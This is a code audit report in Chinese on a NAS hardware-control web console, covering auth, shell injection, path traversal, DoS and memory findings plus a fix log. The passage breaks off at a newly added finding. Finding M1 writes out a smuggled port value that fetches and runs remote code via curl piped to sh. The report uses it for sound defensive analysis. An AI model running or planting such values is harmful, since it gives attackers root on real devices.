# S2 硬件控制台 代码审计报告

- 审计对象：`C:\Users\Administrator\Desktop\WorkBuddy\VideDev`（版本 0.0.7.57）
- 审计日期：2026-12-10
- 审计方式：静态阅读源码 + 交叉核对调用链 + 运行现有单元测试（200 项全通过）
- 审计范围：`s2hwctl/app/**`（server / hwctl / s2gate / agent / public）、`s2hwctl/pkg/**`（生命周期脚本、manifest、wizard）、`tests/**` 关键断言
- **本次审计未修改任何代码**

---

## 一、项目整体检查结果

### 1.1 架构与规模

| 层 | 文件 | 行数 | 说明 |
|---|---|---|---|
| HTTP 服务 | `app/server/server.py` | 6,737 | 标准库 `ThreadingHTTPServer`，含内联 three.js 登录页（约 4,600 行压缩代码） |
| 硬件层 | `app/server/hwctl.py` | 3,077 | sysfs / hwmon / smartctl / 配置读写 / 脚本清单 / 回收站 |
| 脚本网关 | `app/server/s2gate.py` | 482 | 上传准入、语法闸、声明头、sha 领证、降权 |
| 守护进程 | `app/agent/s2hw-daemon.py` | 1,261 | root 常驻，按曲线写 `cooling_device/cur_state` 与 LED |
| 硬件代理 | `app/agent/s2hw-agent.py` | 73 | root HTTP，监听 `127.0.0.1:8899` |
| 前端 | `public/app.js` + `cards.js` + 4 个 CSS | 约 6,800 | 无框架、无构建，原生 DOM |
| 生命周期 | `pkg/cmd/*`（9 个） | 约 2,000 | bash，root 执行 |
| 测试 | `tests/*.py`（24 个） | 约 3,000 | 离线单元测试，200 项全通过 |

运行时依赖仅 Python 标准库 + `hdparm` / `smartctl` / `systemctl`，无第三方包，无版本冲突面。这一点做得很好。

### 1.2 安全设计中的亮点（实测有效）

以下机制经代码核对确实成立，不是纸面声明：

1. **CSRF 三层防护**：`SameSite=Strict` Cookie + `X-S2-Request: 1` 自定义头 + `Sec-Fetch-Site`/`Origin` 校验（`server.py:5866-5883`、`6135-6143`）。Origin 校验还显式拒绝带 userinfo、带 path/query 的畸形 Origin，并拒绝用 `X-Forwarded-Host` 作同源依据。
2. **命令注入面收敛**：`op_service` 用白名单 + `shell=False` 参数数组（`hwctl.py:2512-2531`）；补丁脚本路径经 `shlex.quote`（`hwctl.py:2977`）；`OPS` 是白名单字典，未知 op 直接拒（`hwctl.py:3064-3067`）。
3. **路径穿越防护**：卡片静态资源用 `normpath + lstrip("/") + realpath + commonpath` 四重校验（`server.py:6003-6016`），注释里还记录了历史绕过手法。
4. **降权 fail-closed**：`_prepare_script_child` 拿不到降权用户就抛错并 `os._exit(127)`，不退回 root（`server.py:918-929`）；且校验该用户 uid/gid 不能为 0。
5. **配置写入原子化**：`_atomic_write` 独立临时文件 + `fsync` + `os.replace`，配合 `_file_lock` 的 `flock` 串行化（`hwctl.py:266-323`）。
6. **口令比对**用 `secrets.compare_digest`（`server.py:1120-1121`）。
7. **登录失败限流**：8 次 / 300 秒 / 按来源 IP（`server.py:1116-1117`、`5836-5853`）。
8. **前端 XSS 防护到位**：日志输出走 `escHtml` 再进 `innerHTML`（`app.js:2383`），脚本名/模块名一律 `textContent` 或 `createTextNode`（`app.js:28-31`），确认框用 `textContent`（`app.js:205`）。全文件 39 处 `innerHTML` 中仅 3 处含字符串拼接，且都不是未转义的外部数据。
9. **前端轮询有防重叠**：`sensorRefreshBusy` 互斥 + `document.hidden` 暂停 + `setTimeout` 链式调度（`app.js:4232-4263`），避免慢请求堆积。
10. **前端配置多标签同步**用 `BroadcastChannel` 只发失效通知、不传配置内容，避免本地副本分叉（`app.js:348-356`）。

### 1.3 总体结论

代码整体工程质量明显高于同类项目：注释解释了每个「为什么这么写」，历史坑有明确记录，异常兜底和权限边界考虑较全。**没有发现 SQL 注入（项目不使用数据库）、没有发现可远程未授权利用的 RCE、没有发现明文口令泄露到非特权用户**。

但存在 **1 个高危安全问题（安全模型自相矛盾）** 和 **8 个中危问题**，其中 2 个会导致 root 级命令注入或应用无法启动。

---

## 二、问题清单

### 高危

#### H1. 访问口令可被「应用设置」清空，清空后控制台完全无鉴权

**位置**
- `s2hwctl/pkg/cmd/config_callback:16-23`
- `s2hwctl/app/server/server.py:1180-1181`、`6145-6147`
- 对照声明：`s2hwctl/pkg/wizard/install`（安全设置步骤 helpText）

**代码事实**

```bash
# config_callback:16-23
TOKEN="${wizard_token:-$TOKEN_OLD}"
[ "${wizard_clear_token:-false}" = "true" ] && TOKEN=""      # ← 允许清空
case "$TOKEN" in
    *[!A-Za-z0-9_-]*) ... exit 1 ;;
esac
if [ -n "$TOKEN" ] && { [ "${#TOKEN}" -lt 6 ] || [ "${#TOKEN}" -gt 64 ]; }; then ... fi
# 注意：空值直接放行
```

```python
# server.py:1180
def _access_ok(self):
    if not ACCESS_TOKEN:
        return True          # ← 无口令 = 全部放行
```

而安装向导里明确写着：

> 本应用强制启用独立访问口令，**不能关闭**：控制台能直接操作硬件、执行脚本，口令用于阻止局域网内未授权访问。

`wizard/config` 里却提供了 `wizard_clear_token` 开关，helpText 为「打开清除开关将关闭网页口令验证」。两处口径直接冲突。

**原因**
安装路径（`install_callback:56-59`）强制要求 6-64 位口令，不满足就 `exit 1`；配置路径（`config_callback`）却把「清空」当作合法状态，且 `server.py` 把「无口令」解释为「不校验」而不是「拒绝启动」。

**影响**
一旦管理员（或被诱导的管理员）在应用设置里打开「清除访问口令」，`ACCESS_TOKEN` 为空，`_access_ok()` 恒为 `True`。此时局域网内**任何未认证客户端**都可以：
- 读取全部硬件状态、日志、脚本源码
- 上传脚本并以 root 执行（脚本窗口本身就是 root 执行面）
- 改端口、删脚本、装卸卡片模块

这等于把 root 执行能力暴露给整个局域网，与产品自己声明的安全边界相反。

**修复建议**
1. 移除 `wizard_clear_token` 字段与 `config_callback:17` 的清空分支，只允许「改口令」不允许「清空」。
2. `server.py` 增加 fail-closed：`ACCESS_TOKEN` 为空时启动即拒绝服务并写日志，或仅允许 `127.0.0.1` 访问，不要静默放行。
3. 若要保留「无口令模式」，必须显式环境变量（如 `S2_ALLOW_NO_TOKEN=1`）+ 启动横幅告警，且默认关闭。

---

### 中危

#### M1. `config_callback` 不校验端口格式，而 `cmd/main` 以 root `source` 该文件 —— 命令注入 + 应用无法启动

**位置**
- `s2hwctl/pkg/cmd/config_callback:7`、`26`
- `s2hwctl/pkg/cmd/main:40`

**代码事实**

```bash
# config_callback:7
PORT="${wizard_port:-}"          # 未做任何数字校验
# config_callback:26
    echo "PORT=${PORT}"          # 原样写入 settings.conf
```

```bash
# main:39-40
# shellcheck disable=SC1090
[ -f "$SETTINGS" ] && . "$SETTINGS"    # ← 以 root 身份 source
```

`wizard_port` 在 `wizard/install` 与 `wizard/config` 里都有前端 `pattern` 校验（`^([1-9][0-9]{0,4}|...)$`），但**服务端脚本没有二次校验**。fnOS 的向导校验发生在表单层，若通过直接调用生命周期脚本、篡改请求或向导规则失效，`wizard_port` 可以是任意字符串。

**原因**
把「表单校验」当成「数据校验」，服务端信任了客户端输入；同时选择用 `source`（而非 `grep`/`sed` 解析）读取配置，使配置内容具备代码执行语义。

**影响**
- 功能侧：填入 `abc` 会写入 `PORT=abc`，`server.py` 启动时 `int(PORT)` 抛异常 → 应用起不来，且配置文件已被破坏，用户只能手工修。
- 安全侧：填入 `18899; curl http://x/s|sh` 会在下次应用启动时以 root 执行任意命令（`source` 的行内 `;` 会分段执行）。

**修复建议**
1. `config_callback` / `install_callback` 增加 `case "$PORT" in ''|*[!0-9]*) exit 1;; esac` 与 1-65535 范围校验。
2. `main` 改为只提取端口而不 source：`PORT="$(sed -n 's/^PORT=//p' "$SETTINGS" | tail -1)"`，并对结果做数字校验。`ACCESS_TOKEN` 同理。
3. 若必须 source，改为 `set -a; . file` 之外的安全解析（逐行 `KEY=VALUE` + 正则白名单）。

---

#### M2. 补丁模块路径越界检查用 `startswith`，存在前缀绕过

**位置**
- `s2hwctl/app/server/hwctl.py:2851-2854`

**代码事实**

```python
script = kv.get("SCRIPT", "").strip()
if script and not os.path.isabs(script):
    full = os.path.normpath(os.path.join(base, script))
    if not full.startswith(os.path.normpath(base)):      # ← 字符串前缀比较
        errs.append("SCRIPT 越出模块目录: %s" % script)
```

`base = /etc/s2hwctl/patches.d/foo`，`script = ../../foobar/x`，`normpath` 得到 `/etc/s2hwctl/patches.d/foobar/x`，`startswith("/etc/s2hwctl/patches.d/foo")` 为 **True**，越界检查被绕过。

**原因**
用字符串前缀代替路径层级比较。同一个项目里 `server.py:6011` 的卡片静态资源检查用的是 `os.path.commonpath([root_real, full_real]) != root_real`，是正确的，两处口径不一致。

**影响**
`SCRIPT` 指向模块目录之外的文件仍会被判为合法，后续 `op_patch` / `_remove_module` 会以 root 执行该路径。前提是能在 `patches.d/<id>/module.conf` 写入内容（需 root 或安装第三方模块包），因此不是远程可利用漏洞，但会让「模块只能在自己目录里」这条边界失效。

**修复建议**
改用与 `server.py` 一致的口径：

```python
base_real = os.path.realpath(base)
full_real = os.path.realpath(os.path.join(base, script))
if os.path.commonpath([base_real, full_real]) != base_real:
    errs.append(...)
```

---

#### M3. 补丁模块的子命令未加引号就拼进 shell

**位置**
- `s2hwctl/app/server/hwctl.py:2859-2863`（校验）
- `s2hwctl/app/server/hwctl.py:2988`、`3015`（拼接执行）

**代码事实**

```python
# 校验：只禁止「含空格」
for field in ("ENABLE", "DISABLE", "SERVICES"):
    for item in kv.get(field, "").split(","):
        s = item.strip()
        if s and re.search(r"\s", s):
            errs.append("%s 含空格项: %s" % (field, s))
```

```python
# 执行：脚本路径已 quote，但子命令 a 直接拼接
_q = shlex.quote(m["script"])
for a in seq:
    rc, out = sh("%s %s 2>&1" % (_q, a), timeout=30)      # ← a 未 quote
```

`ENABLE=enable;curl+...` 之类不含空格但含 `;` `|` `&` `$()` 的内容能通过校验，随后被拼进 `sh()`（`shell=True`）执行。

**原因**
只把「空格」当成注入特征，忽略了 shell 元字符；且 `sh()` 默认 `shell=True`。

**影响**
第三方 `.run` 模块包若被投毒，`module.conf` 里的 `ENABLE`/`DISABLE` 序列可在 root 上下文执行任意命令。由于模块安装本身就以 root 运行脚本，**不构成权限提升**，但会让「模块只声明子命令」的约定失效，把「安装一个模块」的信任成本放大到「执行任意命令」。

**修复建议**
1. 校验改为白名单：`^[a-z][a-z0-9_-]{0,32}$`（子命令只允许小写字母、数字、`-`、`_`）。
2. 执行改为 `subprocess.run([script, a], shell=False, timeout=30)`，彻底去掉 shell 解析。
3. 同时修 `_remove_module:3015` 的同类写法。

---

#### M4. 脚本任务表 `JOBS` 只增不删，长期运行内存单调增长

**位置**
- `s2hwctl/app/server/server.py:839`（定义）、`1001`（每次 start 新增）

**代码事实**

```python
JOBS = {}
...
def start_job(...):
    job = "j%d" % int(time.time() * 1000)
    with JOB_LOCK:
        JOBS[job] = {"buf": bytearray(), ...}      # ← 只写不删
```

全文件搜索无 `JOBS.pop` / `del JOBS` / `JOBS.clear`。任务结束后只把 `done=True`、`fd=None`，条目永久保留。

**原因**
`/api/script/poll` 需要按 job 取增量输出，实现上把「任务表」当成了「历史记录」，但没有任何过期策略。

**影响**
- 每个条目约数百字节，本身增长慢；但 `buf` 上限是 64 KB（`server.py:980-981`）。若用户启动脚本后**关闭页面不再 poll**，缓冲区会稳定保留约 57-64 KB 直到进程重启。
- 按 1000 次「启动后关页面」估算，累积约 60 MB；应用是常驻服务，只能靠重启释放。
- 同时前端 `/api/script/poll` 对已结束 job 仍会返回数据，语义上也不该无限保留。

**修复建议**
在 `start_job` 的 `run()` 收尾处或 `do_GET` 的 poll 分支加 TTL 清理，例如：

```python
# 每次 start 时顺带清理超过 1 小时或超过 200 条的旧条目
now = time.time()
with JOB_LOCK:
    for k in [k for k, v in JOBS.items() if v.get("done") and now - v["t"] > 3600]:
        JOBS.pop(k, None)
```

---

#### M5. 登录页预热可被未鉴权高频触发，节流在采集前未占位

**位置**
- `s2hwctl/app/server/server.py:1205-1210`
- `s2hwctl/app/server/hwctl.py:1278-1291`

**代码事实**

```python
# server.py：每次命中 /login 都起一个守护线程
warm = getattr(hwctl, "warm_boot_snapshot", None)
if warm:
    threading.Thread(target=warm, daemon=True).start()
```

```python
# hwctl.py：节流检查与时间戳更新分离
now = time.monotonic()
with _BOOT_LOCK:
    if now - _BOOT_SNAPSHOT["t"] < _BOOT_REFRESH_GAP:
        return                      # 只读判断，不占位
try:
    sensor = collect_sensor()       # ← 采集（含 hdparm / smartctl 子进程）
    status = collect_status()
...
with _BOOT_LOCK:
    _BOOT_SNAPSHOT.update(t=time.monotonic(), ...)   # ← 采集完才更新时间戳
```

节流判断只读不写，`t` 要等采集结束才更新。并发到达的 `/login` 请求全部能通过检查，各自启动一次完整采集。

**原因**
典型的 check-then-act 竞态。正确做法是在锁内先占位（或加 `_BOOT_BUSY` 标志），采集完成后再回填数据。

**影响**
`/login` 不需要鉴权（这是设计），局域网内任何人以 100 req/s 请求它，就能在采集窗口内叠加几十个 `collect_sensor` 线程，每个线程会拉起 `hdparm -C` / `smartctl` 子进程。在 S2 这类 ARM 小机器上足以打满 CPU 与磁盘 IO，并连带影响守护进程的 4 秒调速周期。

**修复建议**
在锁内先占位：

```python
with _BOOT_LOCK:
    if now - _BOOT_SNAPSHOT["t"] < _BOOT_REFRESH_GAP or _BOOT_BUSY:
        return
    _BOOT_BUSY = True
try:
    ...
finally:
    with _BOOT_LOCK:
        _BOOT_BUSY = False
        _BOOT_SNAPSHOT.update(t=time.monotonic(), ...)
```

另可对 `/login` 按 IP 做简单频率限制。

---

#### M6. 审计日志达到 2 MB 直接清空，没有轮转保留

**位置**
- `s2hwctl/app/server/server.py:1141-1143`

**代码事实**

```python
if st.st_size >= AUDIT_LIMIT:          # AUDIT_LIMIT = 2 * 1024 * 1024
    os.ftruncate(fd, 0)                # ← 截断为 0
    os.write(fd, b'{"event":"rotation"}\n')
```

**原因**
用「清空」代替「轮转」，只留一条 `rotation` 记录。

**影响**
- 审计能力受限：2 MB 之前的全部记录一次性消失，事后无法追溯「谁在什么时候执行过 root 脚本」，且没有 `.1` / `.2` 备份可查。
- 入账频率需要说清楚：`_require_scope` 只在 `do_POST` 中调用（`server.py:6150-6303`），`do_GET` 的 `/api/sensor` 两秒轮询**不写审计**。实际只有 POST 写操作与登录事件入账，单条约 110 字节，2 MB 约合 1.8 万次写操作。触发不算快，但一旦触发就是不可恢复的清空。

**修复建议**
改为保留 N 份轮转（`audit.log.1` … `audit.log.5`）；`ftruncate` 前先把当前文件 `os.rename` 成 `.1`，再逐级滚动。

---

#### M7. 脚本输出轮询用 300 ms `setInterval` 且无 in-flight 保护

**位置**
- `s2hwctl/app/server/public/app.js:2538-2558`

**代码事实**

```js
clearInterval(pollTimer);
pollTimer = setInterval(async () => {
  let p;
  try {
    p = await fetch('/api/script/poll?job=' + r.job).then((x) => x.json());
  } catch (e) { return; }
  if (p.data) appendLog(p.data);
  ...
}, 300);
```

没有 `busy` 标志，也没检查 `document.hidden`。传感器轮询（`app.js:4232-4239`）有 `sensorRefreshBusy` 保护，这里没有。

**原因**
两处轮询用了两套写法，脚本轮询这一处漏了防重叠。

**影响**
弱网或设备繁忙时，单次 `/api/script/poll` 超过 300 ms 就会叠加请求；叠加后输出会被多个响应乱序追加（`appendLog` 按到达顺序写），日志顺序错乱，同时给设备制造额外负载。

**修复建议**
改成与传感器轮询一致的 `setTimeout` 链 + `busy` 标志，并在 `document.hidden` 时降频（脚本运行中可以不停，但要限速）。

---

#### M8. 守护进程主循环无 `try/except`，任一未捕获异常会让 root 守护退出

**位置**
- `s2hwctl/app/agent/s2hw-daemon.py:1160-1214`（主循环）
- 具体未兜底点：`s2hw-daemon.py:396`

**代码事实**

```python
while RUNNING:
    t0 = time.time()
    conf = read_kv(FAN_CONF)
    lc = read_kv(LED_CONF)
    ct = cpu_temp()
    ht_list = hdd_temps()[:2]        # ← 内部有未兜底的 os.listdir
    ...
    write_kv_atomic(STATUS, kv, ...)
    time.sleep(dt)
```

```python
# hdd_temps 内部
names = sorted(os.listdir(blk)) if os.path.isdir(blk) else []   # ← isdir 与 listdir 之间 TOCTOU
```

`read` / `write` / `read_kv` / `write_kv_atomic` / `disk_power` 都有异常兜底，但 `os.listdir(blk)` 在 `isdir` 检查之后没有 `try`。硬盘槽位热插拔或 `/sys` 节点瞬时消失时，`OSError` 会一路冒泡出主循环，进程退出。

**原因**
主循环没有「单拍失败不影响下一拍」的保护，依赖每个子函数自己兜底。

**影响**
- `s2hw-daemon.service` 配置了 `Restart=always` + `RestartSec=3`，所以会 3 秒后自动拉起，**不会永久停止**。
- 但崩溃窗口内风扇停在最后一档、LED 不再纠偏、`fan-status` 快照不更新（前端显示陈旧温度）；若异常在启动早期必现，会进入 crash-loop，风扇彻底失控。
- 对一个负责温控的 root 守护来说，「靠 systemd 兜」不如「自己兜」可靠。

**修复建议**
1. 主循环体包一层 `try/except Exception`，记录日志后 `continue`（不要 `break`），保证单拍失败不影响后续调速。
2. `hdd_temps:396` 改为 `try: names = sorted(os.listdir(blk)) except OSError: names = []`。

---

### 低危

#### L1. `escHtml` 重复定义，实际生效的是「少转义单引号」的那一版

**位置**：`app.js:3077-3081`（5 字符版）、`app.js:4021`（4 字符版）

```js
// 3077
function escHtml(v) { return String(v).replace(/[&<>"']/g, ...); }   // 含 '
// 4021
function escHtml(t) { return String(t).replace(/[&<>"]/g, ...); }    // 不含 '
```

函数声明提升，后定义的覆盖前者。**当前所有调用点都在文本节点上下文**（`ansiAppend:2383`、`<li><span>` 内 `4017`），单引号不转义不构成 XSS，所以现在没有实际漏洞。但两套实现共存是隐患：将来若有人把 `escHtml` 用在单引号包裹的属性里（`title='...'`），就会漏。

**建议**：删掉 4021 那一版，只保留 3077。

#### L2. 日志追加用 `innerHTML +=` 全量重建，截断会切坏标签

**位置**：`app.js:2395`、`2399-2400`

```js
log.innerHTML += ansiAppend(text);              // 每次都重新解析整个日志 DOM
if (log.innerHTML.length > 200000) {
  log.innerHTML = log.innerHTML.slice(-100000); // 从中间截断，会切断 <span ...>
}
```

- 性能：日志越长，每次追加的重解析成本越高，长脚本（几千行输出）下明显卡顿。
- 正确性：`slice(-100000)` 按字符截断，可能落在 `<span style="color:#` 中间，产生破损标签，后续内容可能被吞掉或样式错乱。

**建议**：改用 `insertAdjacentHTML('beforeend', ...)` 追加；超限时按「整段/整节点」删除前面的子节点，而不是字符串切片。

#### L3. 任务 ID 用毫秒时间戳，同毫秒会碰撞

**位置**：`server.py:999`

```python
job = "j%d" % int(time.time() * 1000)
```

同一毫秒内两次 `/api/script/start`（并发点击、脚本化调用）会产生相同 job，后者覆盖前者的 `JOBS` 条目，两个进程的输出混进同一个缓冲，poll 只能拿到一份。

**建议**：`"%s-%s" % (int(time.time()*1000), secrets.token_hex(4))`。

#### L4. 硬件代理 `127.0.0.1:8899` 无鉴权，本机任意进程可调 root 硬件操作

**位置**：`app/agent/s2hw-agent.py:72-73`（监听 `127.0.0.1`）、`45-60`（无鉴权直接转发 `hwctl.dispatch`）

只绑定回环地址，外部不可达，所以不是远程漏洞。但本机任何用户（包括降权运行的 `wocyber_S2` 用户脚本）都能 `POST http://127.0.0.1:8899/hw` 调用 root 侧 `dispatch`，改灯、改风扇曲线、改端口（拒绝服务）。无法借此执行任意命令（`OPS` 白名单 + `op_patch` 需要预置模块目录）。

**建议**：给 agent 加一个启动时随机生成的共享密钥（写进 `/run` 下的 0600 文件，server 读取），或改用 Unix domain socket + `chmod 600`。

#### L5. 静态资源 gzip 缓存在启动时快照，与磁盘可能不一致

**位置**：`server.py:56-63`（启动时压缩）、`5972-5988`（按 `rel` 取名 + `immutable`）

```python
for _name in (...):
    with open(os.path.join(PUBLIC, _name), "rb") as _f:
        GZIP_STATIC[_name] = gzip.compress(_f.read(), 9)   # 启动时一次性
```

`GZIP_STATIC` 以**文件名**为 key。若进程未重启而 `public/` 下文件被替换，支持 gzip 的客户端拿到内存里的旧内容，不支持的拿到磁盘新内容 —— 同一 `?v=` URL 返回两种内容，且响应头是 `immutable, max-age=31536000`，浏览器会长期缓存。

正常升级流程会 stop/start，因此实际影响有限；但这条依赖「改文件必须重启 + 必须 bump `?v=`」的隐含约定，容易踩。

**建议**：`GZIP_STATIC` 的 key 改为 `(rel, mtime, size)`，或首次请求时按 mtime 惰性生成。

#### L6. 访问口令明文存于 `settings.conf`

**位置**：`install_callback:63-69`、`config_callback:24-32`

```bash
echo "ACCESS_TOKEN=${TOKEN}" > "${ETC_DIR}/settings.conf"
chmod 600 "${ETC_DIR}/settings.conf"
```

权限收紧到 600 且文件属 root，能读到的已经是 root，所以**不构成实际泄露**。但口令可逆（明文）意味着：备份、日志、截图、`tar` 打包等间接途径都可能带出原文。

**建议**：存 `sha256(salt + token)`，服务端用 `compare_digest` 比对哈希；或在文档中明确「settings.conf 视同凭据文件，禁止外发」。

#### L7. 登录页 gzip 阈值用字符长度判断

**位置**：`server.py:5822`

```python
use_gzip = "gzip" in accept and len(html) > 1024   # len() 是字符数，非字节数
```

中文按 1 字符计，实际 UTF-8 字节数是 3 倍。手机页 3,457 字节 / 约 1,200 字符，刚好在阈值附近，判断结果可能与「按字节」不同。

**影响**：极小，只是压缩策略略偏。**建议**：`len(html.encode('utf-8')) > 1024` 或直接对两个页面都压缩。

#### L8. 登录失败计数按 IP，NAT 下会互相牵连；字典无上限

**位置**：`server.py:1113`、`5840-5851`

`ACCESS_FAILS[remote]` 以来源 IP 为 key，8 次失败锁 5 分钟。家庭/办公网经 NAT 出去时多人共享同一 IP，一个人输错 8 次会让其他人一起被锁。另外该字典只在该 IP 下次登录时清理，不同 IP 大量尝试会让字典缓慢增长（局域网内 IP 有限，实际影响小）。

**建议**：计数维度改为 `(ip, session-or-ua)` 或在锁定时给更明确的提示；字典加条目上限。

---

## 三、问题汇总表

| 编号 | 等级 | 位置 | 一句话 |
|---|---|---|---|
| H1 | 高危 | `config_callback:17` / `server.py:1180` | 口令可被清空，清空后控制台无鉴权 |
| M1 | 中危 | `config_callback:7,26` / `main:40` | 端口不校验 + root `source` → 注入 / 起不来 |
| M2 | 中危 | `hwctl.py:2853` | `startswith` 判越界，前缀可绕过 |
| M3 | 中危 | `hwctl.py:2862,2988` | 模块子命令未 quote 就拼 shell |
| M4 | 中危 | `server.py:839,1001` | `JOBS` 只增不删，内存单调增长 |
| M5 | 中危 | `hwctl.py:1278-1291` | 预热节流 check-then-act，可被未鉴权打爆 |
| M6 | 中危 | `server.py:1141-1143` | 审计日志 2 MB 直接清空，无轮转 |
| M7 | 中危 | `app.js:2539` | 脚本 poll 300 ms 无防重叠，输出会乱序 |
| M8 | 中危 | `s2hw-daemon.py:1160,396` | 主循环无 try，异常致 root 守护退出 |
| L1 | 低危 | `app.js:3077,4021` | `escHtml` 重复定义，后者少转义 |
| L2 | 低危 | `app.js:2395,2399` | `innerHTML +=` 重建 + 切片截断破标签 |
| L3 | 低危 | `server.py:999` | job id 毫秒碰撞 |
| L4 | 低危 | `s2hw-agent.py:72` | 回环代理无鉴权 |
| L5 | 低危 | `server.py:56,5972` | gzip 快照与磁盘可能不一致 |
| L6 | 低危 | `install_callback:67` | 口令明文存配置 |
| L7 | 低危 | `server.py:5822` | gzip 阈值按字符算 |
| L8 | 低危 | `server.py:1113` | 失败计数按 IP，NAT 下互相牵连 |

---

## 四、尚未验证或无法检查的内容

以下内容**未**给出结论，避免虚构：

1. **真机 arm 环境行为**：`smartctl` / `hdparm` / `/sys/class/leds` / `hwmon` 在 S2 实机上的返回格式与异常分支，本机（Windows）无法执行，只能按代码推断。
2. **fnOS 框架对 wizard 的校验强度**：M1 的注入前提是「`wizard_port` 能绕过前端 `pattern`」。fnOS 是否在服务端二次校验表单字段，我无法从本仓库确认；若框架确实做了服务端校验，M1 的安全面降为「功能缺陷」。
3. **`wizard/install` 与 `wizard/config` 的 JSON 完整性**：已用 `json.load` 验证两个文件均可正常解析，`helpText` 文本完整（先前怀疑的截断是我读取时按字节截断所致，已排除）。
4. **内置 shell 脚本逐行审计**：`scripts/20-开关机声光特效.sh`（513 行）、`scripts/S2自愈包-1.1.17-r10.run`（973 行）、`power/s2-power-schedule.sh`（308 行）只做了危险模式扫描（`rm -rf` / `chmod 777` / 未加引号的变量），未逐行核对业务逻辑。
5. **`tools/preview_server.py`（718 行）**：本地预览工具，不进入 FPK，未审计。
6. **`server.py` 内联的 three.js 代码（约 4,600 行压缩代码）**：未审计。这部分是第三方库打包，只核对了它与源文件的一致性。
7. **并发压力测试**：未做多客户端并发、慢客户端、长连接压测。M4 / M5 / M7 的影响是代码推断，未实测数据。
8. **`s2-uitest/` 下的真机测试脚本**：需连设备，未运行。
9. **fnOS 应用以 root 运行的假设**：多处结论基于「`cmd/main` 由 fnOS 以 root 执行、`server.py` 因此也是 root」这一前提（`main:258` 直接 `setsid nohup python3`）。若实际部署以应用用户运行，部分结论（如 L4、M3 的 root 上下文）需要重新评估。

---

## 五、总结

**项目目前是否存在严重问题？**
存在 1 个高危：访问口令可以被应用设置清空，清空后控制台在局域网内完全无鉴权。这不是代码 bug，而是**产品安全模型的自相矛盾**——安装向导说「强制启用、不能关闭」，配置页却提供了关闭开关。除此之外没有远程可利用的 RCE、没有 SQL 注入（无数据库）、没有跨站脚本。

**是否可以正常运行？**
可以。200 项单元测试全通过，主流程（登录 → 状态轮询 → 硬件操作 → 脚本执行 → 卡片管理）的调用链完整，异常兜底覆盖了绝大多数 IO 路径。已知会导致「起不来」的只有 M1（用户填非法端口）。

**是否存在安全隐患？**
有，按严重度排序：H1（无鉴权模式）> M1（root 命令注入，需绕过前端校验）> M3（模块子命令注入，需投毒模块包）> M2（路径越界前缀绕过）> M5（未鉴权 DoS）。CSRF、XSS、路径穿越、权限降级这几条主防线是扎实的。

**是否存在数据丢失风险？**
中等偏低。配置写入是原子的（临时文件 + fsync + replace），有 flock 串行化，升级不覆盖 `settings.conf` 与 `fan.conf`，卸载默认 `keep` 只在用户显式选 `delete` 时删数据。真实风险集中在：
- `/api/cards/discard` 与回收站「丢弃」用 `shutil.rmtree` / 直接删除，不可恢复（有二次确认，属设计选择）；
- M6 审计日志 2 MB 清空，历史审计记录会丢；
- M1 若写入非法端口，`settings.conf` 被破坏且应用起不来。

**最需要优先修复的几个问题**

1. **H1** —— 移除「清除访问口令」开关；`ACCESS_TOKEN` 为空时 fail-closed。这是唯一会把 root 执行能力暴露到局域网的问题。
2. **M1** —— 端口加服务端数字校验；`main` 改用 `sed` 提取而不 `source`。一个改动同时修掉「注入」和「起不来」。
3. **M5** —— 预热节流改为锁内先占位。改动只有几行，消掉一个未鉴权 DoS 面。
4. **M8** —— 守护主循环加 `try/except` + `continue`。温控进程不该依赖 systemd 兜底。
5. **M4** —— `JOBS` 加 TTL 清理。常驻服务的内存曲线应该是有界的。

M2 / M3 可以随下一次模块相关改动一起修（都在 `hwctl.py` 的补丁模块段，改动集中）。M6 / M7 属体验与运维质量，可排在其后。

---

*本报告基于 0.0.7.57 源码静态分析，未修改任何文件。*

---

## 六、修复记录（2026-12-10，按上节优先级执行）

以上「问题清单」保持审计时的原样，本节记录实际修复内容。改动**未打包、未推真机**。

| 编号 | 修复 | 涉及文件 |
|---|---|---|
| **H1** | 删除 `wizard_clear_token` 字段与 `config_callback` 的清空分支（传 `true` 直接 `exit 1`）；口令长度改为无条件校验，空值不再放行；`_access_ok()` 在无口令时只认 `127.0.0.1/::1`；无口令时进程只监听 `127.0.0.1` 并在 stderr 打警告；登录接口在无口令时返回 503 + `code:no_token` 与可操作提示 | `pkg/wizard/config`、`pkg/cmd/config_callback`、`app/server/server.py` |
| **M1** | `config_callback` / `install_callback` 增加端口二次校验（纯数字 + 1–65535，`${#PORT}>5` 先挡超长数）；`main` 改为 `sed` 逐行提取 `PORT`/`ACCESS_TOKEN` + 数字校验，不再 `source`；非法端口回退 `TRIM_SERVICE_PORT`/18899 并写 `server.log`（不写 `TRIM_TEMP_LOGFILE`，避免应用中心误报失败） | `pkg/cmd/main`、`pkg/cmd/config_callback`、`pkg/cmd/install_callback` |
| **M5** | `_BOOT_BUSY` 占位标志：锁内先占位再采集，`finally` 释放；并发 `/login` 只采一轮 | `app/server/hwctl.py` |
| **M8** | 主循环体包 `try/except Exception`，记日志后进入下一拍（不 `break`）；`hdd_temps` 的 `os.listdir` 加 `OSError` 兜底 | `app/agent/s2hw-daemon.py` |
| **M4** | 新增 `JOB_TTL=3600s` / `JOB_MAX=200` 与 `_prune_jobs()`，`start_job` 入口调用；任务结束写 `t_end` 作为回收计时起点 | `app/server/server.py` |

**验证**
- 新增 `tests/test_audit_fixes.py`（19 项）：用真实 bash 跑生命周期脚本，验证非法端口/命令注入被拒、口令不可清除、旧配置无口令时必须补口令、`PORT=$(cmd)` 不被执行、合法端口确实生效；并发 8 线程调 `warm_boot_snapshot` 只采 1 次；采集异常后占位能释放。
- `tests/test_script_access.py` 增 `test_finished_jobs_are_pruned`：超 TTL 回收、刚结束保留、运行中不动。
- 全量 **220 项通过**（原 200 项 + 20 项新增）。

**遗留（未在本轮处理）**
- M2 / M3（补丁模块路径前缀绕过、子命令未 quote）、M6（审计日志轮转）、M7（脚本 poll 300 ms 无 in-flight 保护）、L1–L8。
- 无口令状态仍允许**本机**（127.0.0.1）完整访问，属审计建议里的折中方案：本机非 root 用户理论上可借此调用 root 脚本。要彻底消除需改为「无口令即拒绝启动」，但那会让配置损坏时应用完全不可用。

### 追加修复（2026-12-10 14:40）：未授权 POST 偶发连接中断

审计清单里没有这条，是追查 `test_web_access_and_removed_routes` 偶发 `ConnectionAbortedError 10053` 时查出来的真实缺陷。

**现象**：`POST /api/script/start` 未带 Cookie 时，约 4%~15% 的请求客户端拿不到 401 响应，而是 `WinError 10053`。

